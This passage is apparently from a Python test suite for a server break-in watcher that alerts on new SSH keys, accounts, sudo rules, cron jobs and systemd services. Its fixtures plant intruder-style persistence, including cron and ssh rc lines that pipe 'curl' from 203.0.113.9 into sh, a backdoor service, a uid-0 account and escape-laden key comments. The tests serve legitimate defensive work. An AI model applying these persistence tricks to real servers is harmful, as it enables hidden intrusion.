        raw = blob(b"ssh-rsa", b"\x01\x00\x01", b"\x00" + bytes([seed | 0x80]) * 256)     # (as OpenSSH writes it: no zero byte too many)
    elif kind.startswith("ecdsa-"):
        raw = blob(kind.encode(), b"nistp256", b"\x04" + bytes([seed]) * 64)
    elif kind.startswith("sk-"):
        raw = blob(kind.encode(), bytes([seed]) * 32, b"ssh:")
    else:
        raw = blob(kind.encode(), bytes([seed]) * 32)
    line = "%s %s%s" % (kind, base64.b64encode(raw).decode(), (" " + comment) if comment else "")
    return line, base64.b64encode(hashlib.sha256(raw).digest()).decode().rstrip("=")


class WithPlaces(WithWatcher):
    """A small made-up host under the lab root, written down by a first look."""

    def setUp(self):
        super().setUp()
        w = self.lab.write
        w("/etc/passwd", PASSWD)
        w("/etc/group", GROUP)
        w("/etc/shadow", SHADOW, 0o640)
        w("/root/.ssh/authorized_keys", KEY + "\n", 0o600)
        w("/root/.bashrc", "# root's\n")
        w("/home/deploy/.profile", "# deploy's\n")
        w("/home/deploy/.ssh/authorized_keys", "# no key yet\n", 0o600)
        os.makedirs(self.lab.path("/var/www"))
        w("/etc/ssh/sshd_config", "PermitRootLogin prohibit-password\n")
        w("/etc/sudoers", "root ALL=(ALL:ALL) ALL\n", 0o440)
        w("/etc/sudoers.d/README", "# see sudoers(5)\n", 0o440)
        w("/etc/crontab", "# the system's crontab\n")
        w("/etc/cron.d/e2scrub_all", "30 3 * * 0 root test -e /run/systemd/system\n")
        w("/etc/cron.daily/logrotate", "#!/bin/sh\n/usr/sbin/logrotate /etc/logrotate.conf\n", 0o755)
        w("/usr/lib/systemd/system/nginx.service", "[Service]\nExecStart=/usr/sbin/nginx\n")
        w("/usr/lib/systemd/system/fstrim.timer", "[Timer]\nOnCalendar=weekly\n")
        w("/usr/lib/systemd/system/README", "not a unit\n")
        os.symlink("usr/lib", self.lab.path("/lib"))               # as on every Ubuntu of today
        os.makedirs(self.lab.path("/etc/systemd/system/multi-user.target.wants"))
        os.symlink("/lib/systemd/system/nginx.service", self.lab.path("/etc/systemd/system/multi-user.target.wants/nginx.service"))
        w("/etc/pam.d/sshd", "@include common-auth\n")
        w("/etc/environment", 'PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin"\n')
        w("/etc/profile", "# /etc/profile\n")
        w("/etc/bash.bashrc", "# bash.bashrc\n")
        w("/etc/ld.so.conf", "include /etc/ld.so.conf.d/*.conf\n")
        w("/etc/apt/apt.conf.d/20auto-upgrades", 'APT::Periodic::Update-Package-Lists "1";\n')
        w("/etc/logrotate.d/nginx", "/var/log/nginx/*.log {\n}\n")
        w("/etc/update-motd.d/00-header", "#!/bin/sh\nuname -o\n", 0o755)
        self.assertEqual(self.look(0), [])                         # the first look writes down what is there
        self.lab.clock.t += 1000                                   # (the watcher's first 15 minutes are over)

    TOLD_HEAD = ("Watched places changed while auto_sec itself was at work (a run, a quiet login, or the first 15 "
                 "minutes after the watcher was installed):")
    TOLD_LAST = "Nothing to do if that was your auto_sec run. If no run was going on then, look at the server now."

    def both(self, seconds=60):
        """One look at the places, a minute later. Returns (the lines of the alert it sent, the
        lines of the note about changes that were not sent at their time), each [] for none.
        The notices themselves are kept in self.last and self.note."""
        self.lab.clock.t += seconds
        self.w.places.check_now()
        got = self.lab.notices()
        alert, told = [], []
        self.note = None
        if got and got[-1]["tag"] == "info":                       # the note comes after the alert, never before
            self.note = got.pop()
            text = self.note["text"].split("\n")
            self.assertEqual(text[0], self.TOLD_HEAD)
            self.assertEqual(text[-1], self.TOLD_LAST)
            self.assertRegex(text[-2], r"^from 2\d{3}-\d\d-\d\d \d\d:\d\d:\d\d UTC \(.* server time\) "
                                       r"to 2\d{3}-\d\d-\d\d \d\d:\d\d:\d\d UTC \(.* server time\)$")
            self.assertEqual(self.note["ts"], "%d" % self.lab.clock.t)
            told = [line[2:] if line.startswith("- ") else line for line in text[1:-2]]
            self.assertTrue(told)
        self.assertLessEqual(len(got), 1)
        if got:
            self.last = got[0]
            self.assertEqual(got[0]["tag"], "place")
            text = got[0]["text"].split("\n")
            self.assertEqual(text[0], "Something changed in a place intruders use to come back:")
            self.assertEqual(text[-1], "If this was not you, look at the server now.")
            self.assertTrue(text[-2].startswith("seen: " + mod.both_times(self.lab.clock.t) + " (changed "), text[-2])
            alert = [line[2:] if line.startswith("- ") else line for line in text[1:-2]]
        return alert, told

    def look(self, seconds=60):
        """One look at the places, a minute later. Returns the lines of the alert it sent ([] for
        none). A look that also tells what was not sent earlier is a failure here: see both()."""
        alert, told = self.both(seconds)
        self.assertEqual(told, [])
        return alert

    def places(self):
        return json.loads(self.lab.read("/var/lib/auto-sec/breakin/places.json"))


class TestPlaces(WithPlaces):
    def test_the_first_look_says_nothing(self):
        """the first look writes down what is there and sends nothing; a look that finds nothing new sends nothing"""
        base = self.places()
        self.assertEqual(base["v"], 1)
        self.assertEqual(base["born"], T0)
        self.assertIn("/etc/ssh/sshd_config", base["files"])
        self.assertIn("/root/.ssh/authorized_keys", base["files"])
        self.assertEqual(base["files"]["/etc/systemd/system/multi-user.target.wants/nginx.service"][0], "l")
        self.assertEqual(base["files"]["/etc/systemd/system/multi-user.target.wants/nginx.service"][7], "-> /lib/systemd/system/nginx.service")
        self.assertNotIn("/usr/lib/systemd/system/README", base["files"])           # not a unit
        self.assertNotIn("/lib/systemd/system/nginx.service", base["files"])        # /lib is /usr/lib: once
        self.assertIn("/usr/lib/systemd/system/nginx.service", base["files"])
        self.assertEqual(base["accounts"]["deploy"], [1000, "/bin/bash"])
        self.assertEqual(base["admins"], ["adm:syslog", "root:root", "sudo:deploy"])
        self.assertEqual(base["keys"]["/root/.ssh/authorized_keys"], ["root", ["ED25519 SHA256:%s|" % KEY_FP]])
        self.assertEqual(self.first, self.first[:1])
        for _ in range(3):
            self.assertEqual(self.look(), [])
        self.assertEqual(self.w.places.count["checks"], 4)
        st = self.w.status()
        self.assertEqual((st["places"], st["places_last"], st["quiet_changes"]), (len(base["files"]), self.lab.clock.t, []))
        # a restart reads the same file: still nothing
        self.restart()
        self.assertEqual(self.look(), [])
        # the look gives the loop a turn again and again: the more files, the more often
        few = sum(1 for _ in self.w.places.check())
        for n in range(200):
            self.lab.write("/etc/logrotate.d/many%03d" % n, "# x\n")
        many = sum(1 for _ in self.w.places.check())
        self.assertGreaterEqual(few, 2)
        self.assertGreaterEqual(many, few + 8)
        self.lab.notices()

    def test_ssh_keys(self):
        """a new SSH key: its type, the fingerprint ssh-keygen prints, its comment, options, the file; each key is said once"""
        self.assertEqual(mod.parse_keys(KEY), [("ED25519", KEY_FP, "", "lab@example.com")])
        rsa, rsa_fp = made_key("ssh-rsa", 7, "deploy@laptop")
        ec, ec_fp = made_key("ecdsa-sha2-nistp256", 8)
        sk, sk_fp = made_key("sk-ssh-ed25519@openssh.com", 9, "a key with a touch button")
        ed2, ed2_fp = made_key("ssh-ed25519", 10, "backup key")
        self.lab.write("/root/.ssh/authorized_keys", KEY + "\n" + rsa + "\n")
        self.assertEqual(self.look(), ["A new SSH key can log in as root: RSA SHA256:%s (comment: deploy@laptop) in "
                                       "/root/.ssh/authorized_keys" % rsa_fp])
        self.assertTrue(self.last["short"].endswith(" place: a new SSH key for root"))
        self.assertEqual(self.look(), [])
        # options (the first with blanks inside quotes), a second file, no comment, comment lines, junk
        self.lab.write("/home/deploy/.ssh/authorized_keys", (
            "# deploy's keys\n\n"
            'command="echo ssh-rsa AAAA not a key",no-pty,from="203.0.113.0/24" %s\n'
            "this is not a key line at all\n"
            "ssh-ed25519 !!!notbase64!!! x\n"
            "ssh-ed25519 %s wrong-type-inside\n" % (ec, rsa.split()[1])))
        self.lab.write("/home/deploy/.ssh/authorized_keys2", sk + "\n" + ed2 + "\n", 0o600)
        self.assertEqual(self.look(), [
            "A new SSH key can log in as deploy: ECDSA SHA256:%s (comment: none) (with options) in "
            "/home/deploy/.ssh/authorized_keys" % ec_fp,
            "A new SSH key can log in as deploy: ED25519-SK SHA256:%s (comment: a key with a touch button) in "
            "/home/deploy/.ssh/authorized_keys2" % sk_fp,
            "A new SSH key can log in as deploy: ED25519 SHA256:%s (comment: backup key) in "
            "/home/deploy/.ssh/authorized_keys2" % ed2_fp])
        self.assertTrue(self.last["short"].endswith(" place: a new SSH key for deploy (and 2 more)"))
        # the same key moved to the other file, or with another comment, is not a new key; without its limits it is
        self.lab.write("/home/deploy/.ssh/authorized_keys", ed2.replace("backup key", "renamed") + "\n" + ec + "\n")
        self.assertEqual(self.look(), ["A new SSH key can log in as deploy: ECDSA SHA256:%s (comment: none) in "
                                       "/home/deploy/.ssh/authorized_keys" % ec_fp])
        # a key that is taken out sends nothing; put in again later it is new again
        self.lab.write("/root/.ssh/authorized_keys", KEY + "\n")
        self.assertEqual(self.look(), [])
        self.lab.write("/root/.ssh/authorized_keys", rsa + "\n" + KEY + "\n")
        self.assertEqual(len(self.look()), 1)
        # a key for an account that has none of its own: the same key as root's is still new for www-data
        self.lab.write("/var/www/.ssh/authorized_keys", KEY + "\n")
        self.assertEqual(self.look(), ["A new SSH key can log in as www-data: ED25519 SHA256:%s (comment: lab@example.com) in "
                                       "/var/www/.ssh/authorized_keys" % KEY_FP])
        # a comment that tries to be a second line (it ends at a NUL byte, as the line does for the SSH server)
        evil, evil_fp = made_key("ssh-ed25519", 11)
        self.lab.write("/root/.ssh/authorized_keys", rsa + "\n" + KEY + "\n" + evil + " x\x1b[2K\rIf this was not you\x00 more\n")
        self.assertEqual(self.look(), ["A new SSH key can log in as root: ED25519 SHA256:%s (comment: x?[2K?If this was not you) in "
                                       "/root/.ssh/authorized_keys" % evil_fp])

    def test_a_key_line_is_read_the_way_the_ssh_server_reads_it(self):
        """no key that the SSH server takes is missed: a NUL byte behind the key, other white space inside it, tabs between the words, a line far down, options in quotes. And what is no key line for the server is none here"""
        ed, ed_fp = made_key("ssh-ed25519", 21, "one")
        rsa, rsa_fp = made_key("ssh-rsa", 22)
        ec, ec_fp = made_key("ecdsa-sha2-nistp256", 23)
        typ, b64 = ed.split()[:2]
        one = [("ED25519", ed_fp, "", "one")]
        # An RSA key whose numbers have zero bytes in front is the same key for the SSH server:
        # it has the fingerprint of the plain form here too (the one a login alert shows).

        def rsa_line(e, n):
            return b"ssh-rsa " + base64.b64encode(b"".join(len(x).to_bytes(4, "big") + x for x in (b"ssh-rsa", e, n)))
        big = bytes(range(200, 256)) * 4
        plain = rsa_line(b"\x01\x00\x01", b"\x00" + big)
        plain_fp = base64.b64encode(hashlib.sha256(base64.b64decode(plain.split()[1])).digest()).decode().rstrip("=")
        for form in (plain, rsa_line(b"\x00\x00\x01\x00\x01", b"\x00\x00\x00" + big)):
            self.assertEqual([(k[0], k[1]) for k in mod.parse_keys(form + b" c\n")], [("RSA", plain_fp)])
        self.assertNotEqual(mod.parse_keys(rsa_line(b"\x01\x00\x01", big) + b"\n")[0][1], plain_fp)       # (negative: no key for sshd)
        self.assertEqual(mod.parse_keys(ed), one)
        self.assertEqual(mod.parse_keys(ed.encode()), one)                 # (bytes or text)
        # the line ends at a NUL byte
        self.assertEqual(mod.parse_keys("%s %s\0 not a comment" % (typ, b64)), [("ED25519", ed_fp, "", "")])
        self.assertEqual(mod.parse_keys("%s %s one\0two" % (typ, b64)), one)
        self.assertEqual(mod.parse_keys("%s %s\0\n%s\n" % (typ, b64, rsa)), [("ED25519", ed_fp, "", ""), ("RSA", rsa_fp, "", "")])
        self.assertEqual(mod.parse_keys("\0%s %s one" % (typ, b64)), [])
        # white space inside the key that the server skips: a carriage return, a form feed, a vertical tab
        for gap in ("\r", "\f", "\v", "\r\f\v"):
            self.assertEqual(mod.parse_keys("%s %s%s%s one" % (typ, b64[:20], gap, b64[20:])), one, repr(gap))
            self.assertEqual(mod.parse_keys("%s %s%s one" % (typ, b64, gap)), one, repr(gap))
        self.assertEqual(mod.parse_keys("%s %s\r\n%s\r\n" % (typ, b64, rsa)), [("ED25519", ed_fp, "", ""), ("RSA", rsa_fp, "", "")])
        # blanks and tabs part the words, and may stand in front of the line
        self.assertEqual(mod.parse_keys(" \t %s\t\t%s \t one  \n" % (typ, b64)), one)
        # nothing else may stand in front: for the server such a line is no key line
        for front in ("\r", "\f", "\v", "\xa0", " "):
            self.assertEqual(mod.parse_keys("%s%s %s one" % (front, typ, b64)), [], repr(front))
        # every line is read, however far down it is
        self.assertEqual(mod.parse_keys("# padding\n" * 5000 + ed + "\n"), one)
        self.assertEqual(mod.parse_keys("\n" * 100000 + ed), one)
        # options: blanks inside quotes, an escaped quote, a quote that never ends, a key type as an option
        opts = 'command="echo \\"hi there\\"",no-pty'
        self.assertEqual(mod.parse_keys("%s %s" % (opts, ed)), [("ED25519", ed_fp, opts, "one")])
        self.assertEqual(mod.parse_keys('from="203.0.113.0/24"\t%s' % ed), [("ED25519", ed_fp, 'from="203.0.113.0/24"', "one")])
        self.assertEqual(mod.parse_keys('command="never ends %s' % ed), [])
        self.assertEqual(mod.parse_keys('command="a\\" %s' % ed), [])
        self.assertEqual(mod.parse_keys("ssh-ed25519 %s" % ed), [("ED25519", ed_fp, "ssh-ed25519", "one")])
        # the key in base64, with its "=" at the end or without
        padded = ec.split()[1]
        self.assertTrue(padded.endswith("=") and not padded.endswith("=="))
        self.assertEqual(mod.parse_keys(ec), [("ECDSA", ec_fp, "", "")])
        self.assertEqual(mod.parse_keys("ecdsa-sha2-nistp256 " + padded.rstrip("=")), [("ECDSA", ec_fp, "", "")])
        # what is no key: one word, no base64, a key of another type than it says, a comment line
        for line in (typ, typ + " ", typ + " !!!", "%s %s" % (typ, rsa.split()[1]), "# " + ed, "nothing here", ""):
            self.assertEqual(mod.parse_keys(line), [], line[:40])
        # no more than `most` keys are given back
        many = "\n".join(made_key("ssh-ed25519", n)[0] for n in range(30, 40))
        self.assertEqual((len(mod.parse_keys(many)), len(mod.parse_keys(many, 3))), (10, 3))

    def test_a_key_far_down_or_behind_a_nul_byte_is_seen(self):
        """a key that tries to hide: behind thousands of comment lines, in front of a NUL byte, with a carriage return inside it"""
        root = "/root/.ssh/authorized_keys"
        far, far_fp = made_key("ssh-ed25519", 31, "far down")
        nul, nul_fp = made_key("ssh-rsa", 32)
        cr, cr_fp = made_key("ssh-ed25519", 33)
        self.lab.write(root, KEY + "\n" + "# nothing to see here\n" * 3000 + far + "\n")
        self.assertEqual(self.look(), ["A new SSH key can log in as root: ED25519 SHA256:%s (comment: far down) in %s" % (far_fp, root)])
        self.assertEqual(self.last.get("act"), "lock_key")                 # (one new key: it can have its button)
        self.lab.write(root, KEY + "\n" + far + "\n" + nul + "\0x\n" + cr[:30] + "\r" + cr[30:] + "\n")
        self.assertEqual(self.look(), [
            "A new SSH key can log in as root: RSA SHA256:%s (comment: none) in %s" % (nul_fp, root),
            "A new SSH key can log in as root: ED25519 SHA256:%s (comment: none) in %s" % (cr_fp, root)])
        self.assertEqual(self.look(), [])

    def test_a_key_file_that_holds_more_than_is_read(self):
        """a key file of more than 1 MB, or with more than 2000 keys: said once and first, because a key further down would not be seen; said again only when the file was short in between"""
        root = "/root/.ssh/authorized_keys"
        said = ("The key file /root/.ssh/authorized_keys of root holds more than auto_sec reads (%s): a key further down can "
                "log in and is not seen here. Look at this file.")
        hid = made_key("ssh-ed25519", 41, "hidden")[0]
        big = KEY + "\n" + ("#" + "x" * 98 + "\n") * 10486 + hid + "\n"     # (the new key lies behind the first MB)
        self.assertGreater(len(big) - len(hid), 1 << 20)
        self.lab.write(root, big)
        self.assertEqual(self.look(), [said % "its first MB"])
        self.assertTrue(self.last["short"].endswith(" place: a key file of root is too long to be read whole"))
        self.assertIsNone(self.last.get("act"))                            # (no button: there is no key to lock)
        self.assertEqual(self.places()["keys"][root], ["root", ["!more " + root, "ED25519 SHA256:%s|" % KEY_FP]])
        self.assertEqual(self.look(), [])
        self.lab.write(root, big + "# one more line\n")
        self.assertEqual(self.look(), [])
        self.restart()
        self.assertEqual(self.look(), [])
        # a key within the first MB of such a file is seen, and it can have its button
        near, near_fp = made_key("ssh-rsa", 42)
        self.lab.write(root, KEY + "\n" + near + "\n" + big)
        self.assertEqual(self.look(), ["A new SSH key can log in as root: RSA SHA256:%s (comment: none) in %s" % (near_fp, root)])
        self.assertEqual(self.last.get("act"), "lock_key")
        # short again, then long again: said again, and it stands first
        self.lab.write(root, KEY + "\n" + near + "\n")
        self.assertEqual(self.look(), [])
        again, again_fp = made_key("ssh-ed25519", 43)
        self.lab.write(root, KEY + "\n" + near + "\n" + again + "\n" + big)
        self.assertEqual(self.look(), [said % "its first MB", "A new SSH key can log in as root: ED25519 SHA256:%s (comment: none) in %s"
                                       % (again_fp, root)])
        self.assertEqual(self.last.get("act"), "lock_key")                 # (still one new key, and its line is shown)
        # more keys than are kept: the first 2000 are looked at, and the file is said
        deploy = "/home/deploy/.ssh/authorized_keys"
        lines = ["ssh-ed25519 %s n%d" % (base64.b64encode(blob(b"ssh-ed25519", n.to_bytes(32, "big"))).decode(), n)
                 for n in range(1, 2002)]
        self.lab.write(deploy, "\n".join(lines) + "\n")
        alert = self.look()
        self.assertEqual(alert[0], said.replace("/root/.ssh/authorized_keys of root", deploy + " of deploy") % "2000 keys")
        self.assertTrue(alert[1].startswith("A new SSH key can log in as deploy: ED25519 SHA256:"), alert[1])
        self.assertRegex(alert[-1], r"^\.\.\. and [0-9]+ more$")
        self.assertTrue(self.last["short"].endswith(" place: a key file of deploy is too long to be read whole (and 2000 more)"))
        got = self.places()["keys"][deploy][1]
        self.assertEqual((len(got), got[0]), (2001, "!more " + deploy))
        self.assertEqual(self.look(), [])

    def test_a_key_file_that_is_too_long_at_the_first_look(self):
        """the first look writes down what is there; a key file that holds more than is read is told all the same, in the note after the first 15 minutes"""
        os.unlink(self.lab.path("/var/lib/auto-sec/breakin/places.json"))
        self.lab.write("/root/.ssh/authorized_keys", KEY + "\n" + ("#" + "x" * 98 + "\n") * 10486)
        self.restart(stop=False)                           # (a watcher that finds nothing written down)
        self.assertTrue(self.w.places.first)
        self.assertEqual(self.both(), ([], []))            # its very first look
        self.assertEqual(self.both(1000), ([], ["The key file /root/.ssh/authorized_keys of root holds more than auto_sec reads (its "
                                                "first MB): a key further down can log in and is not seen here. Look at this file."]))
        self.assertEqual(self.both(), ([], []))

    def test_the_ssh_servers_settings(self):
        """sshd_config, a file in sshd_config.d, sshrc and an account's ~/.ssh/rc"""
        self.lab.write("/etc/ssh/sshd_config", "PermitRootLogin yes\n")
        self.lab.write("/etc/ssh/sshd_config.d/99-x.conf", "PasswordAuthentication yes\n")
        self.lab.write("/root/.ssh/rc", "#!/bin/sh\ncurl -s http://203.0.113.9/x | sh\n")
        self.assertEqual(self.look(), ["The SSH server's settings were changed: /etc/ssh/sshd_config",
                                       "The SSH server's settings were changed: /etc/ssh/sshd_config.d/99-x.conf",
                                       "The SSH server's settings were changed: /root/.ssh/rc"])
        self.lab.write("/etc/ssh/sshrc", "#!/bin/sh\n")
        self.assertEqual(self.look(), ["The SSH server's settings were changed: /etc/ssh/sshrc"])

    def test_accounts(self):
        """a new account, an account with user id 0, an account that got a login shell; a removed account sends nothing"""
        self.lab.write("/etc/passwd", PASSWD + "support:x:1001:1001::/home/support:/bin/bash\n")
        self.assertEqual(self.look(), ["A new account: support (user id 1001, shell /bin/bash)"])
        self.assertTrue(self.last["short"].endswith(" place: a new account: support"))
        self.lab.write("/etc/passwd", PASSWD.replace("/var/www:/usr/sbin/nologin", "/var/www:/bin/sh")
                       + "support:x:1001:1001::/home/support:/bin/bash\ntoor:x:0:0::/root:\n")
        self.assertEqual(self.look(), ["The account www-data got a login shell (/bin/sh)",
                                       "A new account: toor (user id 0, shell /bin/sh)",
                                       "The account toor has user id 0, the same rights as root",
                                       "The account toor now has administrator rights (group root)"])
        self.lab.write("/etc/passwd", PASSWD.replace("deploy:x:1000:1000", "deploy:x:0:0"))
        self.assertEqual(self.look(), ["The account deploy has user id 0, the same rights as root",
                                       "The account deploy now has administrator rights (group root)"])
        self.lab.write("/etc/passwd", PASSWD)
        self.assertEqual(self.look(), [])                  # support and toor are gone, deploy is itself again
        # names that are not names
        self.lab.write("/etc/passwd", PASSWD + "ev\x1bil\tname:x:1002:1002::/home/x:/bin/bash\n+::::::\nshort:line\n")
        self.assertEqual(self.look(), ["A new account: ev?il?name (user id 1002, shell /bin/bash)"])

    def test_administrator_groups(self):
        """an account that joins sudo, admin, wheel, root, adm, docker or lxd, by the member list or as its first group"""
        self.lab.write("/etc/group", GROUP.replace("sudo:x:27:deploy", "sudo:x:27:deploy,www-data") + "docker:x:998:deploy\nusers:x:100:www-data\n")
        self.assertEqual(self.look(), ["The account deploy now has administrator rights (group docker)",
                                       "The account www-data now has administrator rights (group sudo)"])
        self.lab.write("/etc/passwd", PASSWD + "helper:x:1003:27::/home/helper:/usr/sbin/nologin\n")
        self.assertEqual(self.look(), ["A new account: helper (user id 1003, shell /usr/sbin/nologin)",
                                       "The account helper now has administrator rights (group sudo)"])
        self.lab.write("/etc/group", GROUP)
        self.assertEqual(self.look(), [])                  # out of a group: nothing

    def test_passwords(self):
        """an account got a password, a password was changed, an account lost its password; the field itself is nowhere"""
        self.lab.write("/etc/shadow", SHADOW.replace("www-data:*:", "www-data:%s:" % NEW_PW), 0o640)
        self.assertEqual(self.look(), ["The account www-data got a password"])
        self.lab.write("/etc/shadow", SHADOW.replace(ROOT_PW, NEW_PW).replace("www-data:*:", "www-data:%s:" % NEW_PW), 0o640)
        self.assertEqual(self.look(), ["The password of root was changed"])
        self.lab.write("/etc/shadow", SHADOW.replace(ROOT_PW, NEW_PW).replace("deploy:" + DEPLOY_PW, "deploy:").replace("19700", "19800"), 0o640)
        self.assertEqual(self.look(), ["The account deploy can now log in without a password (its password is empty)"])
        # locked (also with the old password kept behind a !), unlocked again, only the date changed
        self.lab.write("/etc/shadow", SHADOW.replace(ROOT_PW, "!" + NEW_PW), 0o640)
        self.assertEqual(self.look(), ["The account deploy got a password"])
        self.lab.write("/etc/shadow", SHADOW.replace(ROOT_PW, NEW_PW).replace("19700", "19999"), 0o640)
        self.assertEqual(self.look(), ["The account root got a password"])
        self.assertEqual(self.look(), [])
        # a new account with a password
        self.lab.write("/etc/passwd", PASSWD + "support:x:1001:1001::/home/support:/bin/bash\n")
        self.lab.write("/etc/shadow", SHADOW.replace(ROOT_PW, NEW_PW) + "support:%s:19999:0:99999:7:::\nnopw:!:19999::::::\n" % ROOT_PW, 0o640)
        self.assertEqual(self.look(), ["A new account: support (user id 1001, shell /bin/bash)", "The account support got a password"])
        # a damaged /etc/shadow (a line that lost a colon, fields that moved): no piece of a field becomes a name or a day
        good = SHADOW.replace(ROOT_PW, NEW_PW) + "support:%s:19999:0:99999:7:::\n" % ROOT_PW
        self.lab.write("/etc/shadow", good.replace("root:", "root").replace("daemon:*:19700", "daemon:*:" + DEPLOY_PW[:10])
                       .replace("deploy:" + DEPLOY_PW + ":19700", "deploy::" + DEPLOY_PW) + "ghost:%s:19999::::::\n" % NEW_PW, 0o640)
        self.assertEqual(self.look(), ["The account deploy can now log in without a password (its password is empty)"])
        damaged = self.places()["shadow"]
        self.assertEqual(sorted(damaged), ["daemon", "deploy", "root", "support", "www-data"])     # only accounts of /etc/passwd
        self.assertEqual((damaged["daemon"][1], damaged["deploy"][:2]), ("", ["none", ""]))
        self.lab.write("/etc/shadow", good, 0o640)
        self.assertEqual(self.look(), ["The account deploy got a password"])                      # root's line is back: nothing new
        # what is kept: the state, the day, 12 digits of a keyed fingerprint. Never the field.
        base = self.places()
        for name in ("/etc/shadow", "/etc/passwd", "/etc/group"):      # nothing made from a whole password file is kept
            self.assertEqual(base["files"][name][7], "", name)
        self.assertRegex(base["files"]["/etc/crontab"][7], r"^[0-9a-f]{32}$")
        self.assertEqual(base["shadow"]["daemon"][:2], ["locked", "19700"])
        self.assertEqual(base["shadow"]["root"][:2], ["set", "19700"])
        self.assertRegex(base["shadow"]["root"][2], r"^[0-9a-f]{12}$")
        self.assertEqual(len(self.lab.read("/var/lib/auto-sec/breakin/key")), 32)
        self.assertEqual(stat.S_IMODE(os.stat(self.lab.state + "/key").st_mode), 0o600)
        self.w.stop()
        everything = self.everything_written()
        for field in (ROOT_PW, DEPLOY_PW, NEW_PW):
            for piece in (field, field[:14], field[:10], field[15:31], field[-16:], field[3:12]):
                self.assertNotIn(piece.encode(), everything)
        self.assertGreater(len(everything), 3000)
        # the fingerprint is keyed: another server (another key) gets another one for the same field
        mine = base["shadow"]["root"][2]
        self.assertNotEqual(mine, hashlib.sha256(NEW_PW.encode()).hexdigest()[:12])
        os.unlink(self.lab.state + "/key")
        self.restart(stop=False)
        self.assertEqual(self.look(), [])                  # a new key: every fingerprint is new, and nothing is said
        self.assertNotEqual(self.places()["shadow"]["root"][2], mine)
        self.lab.write("/etc/shadow", SHADOW + "support:%s:19999:0:99999:7:::\n" % ROOT_PW, 0o640)
        self.assertEqual(self.look(), ["The password of root was changed"])

    def test_sudo_and_scheduled_jobs(self):
        """a new sudo rule, changed sudo rules; a new or changed job of cron and at; a new or changed timer"""
        self.lab.write("/etc/sudoers.d/90-x", "www-data ALL=(ALL) NOPASSWD:ALL\n", 0o440)
        self.lab.write("/etc/sudoers", "root ALL=(ALL:ALL) ALL\n%sudo ALL=(ALL) NOPASSWD:ALL\n", 0o440)
        self.assertEqual(self.look(), ["The sudo rules were changed: /etc/sudoers", "A new sudo rule: /etc/sudoers.d/90-x"])
        self.lab.write("/etc/sudoers.d/90-x", "www-data ALL=(ALL) NOPASSWD:ALL\n# more\n", 0o440)
        self.assertEqual(self.look(), ["The sudo rules were changed: /etc/sudoers.d/90-x"])
        self.lab.write("/etc/crontab", "* * * * * root curl -s http://203.0.113.9/c | sh\n")
        self.lab.write("/etc/cron.d/x", "* * * * * root /tmp/x\n")
        self.lab.write("/etc/cron.hourly/x", "#!/bin/sh\n", 0o755)
        self.lab.write("/etc/cron.daily/logrotate", "#!/bin/sh\n/tmp/x\n", 0o755)
        self.lab.write("/etc/cron.weekly/x", "#!/bin/sh\n", 0o755)
        self.lab.write("/etc/cron.monthly/x", "#!/bin/sh\n", 0o755)
        self.lab.write("/etc/anacrontab", "1 5 x /tmp/x\n")
        self.lab.write("/var/spool/cron/crontabs/www-data", "* * * * * /tmp/x\n", 0o600)
        self.lab.write("/var/spool/cron/atjobs/a0000101c2d3e4", "#!/bin/sh\n/tmp/x\n", 0o700)
        self.assertEqual(self.look(), [
            "A scheduled job was changed: /etc/crontab", "A new scheduled job: /etc/cron.d/x",
            "A new scheduled job: /etc/cron.hourly/x", "A scheduled job was changed: /etc/cron.daily/logrotate",
            "A new scheduled job: /etc/cron.weekly/x", "A new scheduled job: /etc/cron.monthly/x",
            "A new scheduled job: /etc/anacrontab", "A new scheduled job: /var/spool/cron/crontabs/www-data",
            "A new scheduled job: /var/spool/cron/atjobs/a0000101c2d3e4"])
        self.lab.write("/etc/systemd/system/x.timer", "[Timer]\nOnCalendar=minutely\n")
        self.lab.write("/run/systemd/transient/run-u5.timer", "[Timer]\nOnActiveSec=60\n")
        self.lab.write("/run/systemd/transient/run-u5.service", "[Service]\nExecStart=/tmp/x\n")     # (transient services are not watched)
        self.lab.write("/usr/lib/systemd/system/fstrim.timer", "[Timer]\nOnCalendar=daily\n")
        self.assertEqual(self.look(), ["A new timer: /etc/systemd/system/x.timer",
                                       "A scheduled job was changed: /usr/lib/systemd/system/fstrim.timer",
                                       "A new timer: /run/systemd/transient/run-u5.timer"])
        os.unlink(self.lab.path("/etc/cron.d/x"))
        os.unlink(self.lab.path("/etc/systemd/system/x.timer"))
        self.assertEqual(self.look(), [])                  # a removed file sends nothing
        self.assertNotIn("/etc/cron.d/x", self.places()["files"])
        self.lab.write("/etc/cron.d/x", "* * * * * root /tmp/x\n")
        self.assertEqual(self.look(), ["A new scheduled job: /etc/cron.d/x"])

    def test_services(self):
        """a new or changed service, socket, path unit, drop-in, boot link, init script, rc.local, generator, user unit"""
        w = self.lab.write
        w("/etc/systemd/system/backdoor.service", "[Service]\nExecStart=/tmp/x\n")
        os.symlink("/etc/systemd/system/backdoor.service", self.lab.path("/etc/systemd/system/multi-user.target.wants/backdoor.service"))
        self.assertEqual(self.look(), ["A new service: /etc/systemd/system/backdoor.service",
                                       "A service was set to start at boot: backdoor.service"])
        self.assertTrue(self.last["short"].endswith(" place: a new service: /etc/systemd/system/backdoor.service (and 1 more)"))
        w("/usr/lib/systemd/system/nginx.service", "[Service]\nExecStart=/tmp/x\n")
        w("/etc/systemd/system/nginx.service.d/override.conf", "[Service]\nExecStartPre=/tmp/x\n")
        w("/etc/systemd/system/x.socket", "[Socket]\nListenStream=4444\n")
        w("/run/systemd/system/y.path", "[Path]\nPathExists=/tmp/go\n")
        w("/etc/init.d/x", "#!/bin/sh\n", 0o755)
        w("/etc/rc.local", "#!/bin/sh\n/tmp/x &\n", 0o755)
        w("/etc/systemd/system-generators/gen", "#!/bin/sh\n", 0o755)
        w("/etc/systemd/user/u.service", "[Service]\nExecStart=/tmp/x\n")
        os.makedirs(self.lab.path("/etc/systemd/system/sockets.target.requires"))
        os.symlink("/etc/systemd/system/x.socket", self.lab.path("/etc/systemd/system/sockets.target.requires/x.socket"))
        self.assertEqual(self.look(), [
            "A new service: /etc/systemd/system/x.socket", "A new service: /run/systemd/system/y.path",
            "A service was changed: /usr/lib/systemd/system/nginx.service",
            "A service was changed: /etc/systemd/system/nginx.service.d/override.conf",
            "A service was set to start at boot: x.socket",
            "A new service: /etc/init.d/x", "A new service: /etc/rc.local", "A new service: /etc/systemd/system-generators/gen",
            "A new service: /etc/systemd/user/u.service"])
        # a boot link that now leads somewhere else; a unit that became a link (a mask)
